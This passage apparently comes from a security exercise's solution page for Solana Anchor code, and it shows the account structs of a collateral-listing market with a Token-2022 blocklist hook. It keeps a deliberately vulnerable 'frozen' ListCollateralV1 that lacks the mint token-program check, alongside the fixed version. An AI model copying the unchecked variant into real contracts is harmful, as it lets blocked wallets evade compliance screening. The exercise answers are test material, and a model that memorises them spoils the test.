                    listing,
                    token_program,
                    system_program,
                }
                .to_account_metas(None),
                crate::instruction::ListCollateralV1 {}.data(),
            ),
            Target::Current => (
                crate::accounts::ListCollateral {
                    lister,
                    mint,
                    listing,
                    token_program,
                    system_program,
                }
                .to_account_metas(None),
                crate::instruction::ListCollateral {}.data(),
            ),
        };
        Instruction {
            program_id: crate::ID,
            accounts,
            data,
        }
    }
}

#[derive(Accounts)]
pub struct InitMarket<'info> {
    #[account(mut)]
    pub admin: Signer<'info>,
    #[account(init, payer = admin, space = 8 + Market::INIT_SPACE, seeds = [b"market"], bump)]
    pub market: Account<'info, Market>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(wallet: Pubkey)]
pub struct BlockWallet<'info> {
    #[account(mut)]
    pub admin: Signer<'info>,
    #[account(seeds = [b"market"], bump, has_one = admin)]
    pub market: Account<'info, Market>,
    #[account(
        init,
        payer = admin,
        space = 8 + Blocked::INIT_SPACE,
        seeds = [b"blocked", wallet.as_ref()],
        bump
    )]
    pub blocked: Account<'info, Blocked>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct InitializeExtraAccountMetaList<'info> {
    #[account(mut)]
    pub payer: Signer<'info>,
    /// CHECK: created here at the PDA the transfer hook interface prescribes for `mint`.
    #[account(mut, seeds = [b"extra-account-metas", mint.key().as_ref()], bump)]
    pub extra_account_meta_list: UncheckedAccount<'info>,
    pub mint: InterfaceAccount<'info, Mint>,
    pub system_program: Program<'info, System>,
}

/// The accounts Token-2022 passes to the hook: source, mint, destination, authority, the validation
/// account, then the extra accounts that the validation account lists.
#[derive(Accounts)]
pub struct TransferHook<'info> {
    /// CHECK: the source token account; the hook does not read it.
    pub source: UncheckedAccount<'info>,
    /// CHECK: the mint; the hook does not read it.
    pub mint: UncheckedAccount<'info>,
    /// CHECK: the destination token account; the hook does not read it.
    pub destination: UncheckedAccount<'info>,
    /// CHECK: the authority of the transfer; its address picks the `Blocked` entry.
    pub authority: UncheckedAccount<'info>,
    /// CHECK: the validation account of this mint.
    #[account(seeds = [b"extra-account-metas", mint.key().as_ref()], bump)]
    pub extra_account_meta_list: UncheckedAccount<'info>,
    /// CHECK: the `Blocked` entry of `authority`, which exists only when the wallet is blocked.
    pub blocked: UncheckedAccount<'info>,
}

/// The accounts of `list_collateral_v1`, the frozen copy.
#[derive(Accounts)]
pub struct ListCollateralV1<'info> {
    #[account(mut)]
    pub lister: Signer<'info>,
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        init,
        payer = lister,
        space = 8 + Listing::INIT_SPACE,
        seeds = [b"listing", mint.key().as_ref()],
        bump
    )]
    pub listing: Account<'info, Listing>,
    pub token_program: Interface<'info, TokenInterface>,
    pub system_program: Program<'info, System>,
}

/// The accounts of `list_collateral`, the instruction to fix.
#[derive(Accounts)]
pub struct ListCollateral<'info> {
    #[account(mut)]
    pub lister: Signer<'info>,
    #[account(mint::token_program = token_program)]
    pub mint: InterfaceAccount<'info, Mint>,
    #[account(
        init,
        payer = lister,
        space = 8 + Listing::INIT_SPACE,
        seeds = [b"listing", mint.key().as_ref()],
        bump
    )]
    pub listing: Account<'info, Listing>,
    pub token_program: Interface<'info, TokenInterface>,
    pub system_program: Program<'info, System>,
}

#[account]
#[derive(InitSpace)]
pub struct Market {
    pub admin: Pubkey,
}

#[account]
#[derive(InitSpace)]
pub struct Blocked {
    pub wallet: Pubkey,
}

#[account]
#[derive(InitSpace)]
pub struct Listing {
    pub mint: Pubkey,
    /// The token program the lister named.
    pub token_program: Pubkey,
    pub lister: Pubkey,
}

#[error_code]
pub enum PolicyError {
    #[msg("a Token-2022 mint must carry the screening hook of this program")]
    MissingComplianceHook,
    #[msg("the wallet is blocked")]
    WalletBlocked,
    #[msg("the extra account is not the blocklist entry of the authority")]
    WrongBlockedAccount,
}
```

Full tested solution: [`anchor/solutions/p1320_token_program_mismatch_bypass/src/lib.rs`](../anchor/solutions/p1320_token_program_mismatch_bypass/src/lib.rs)

</details>
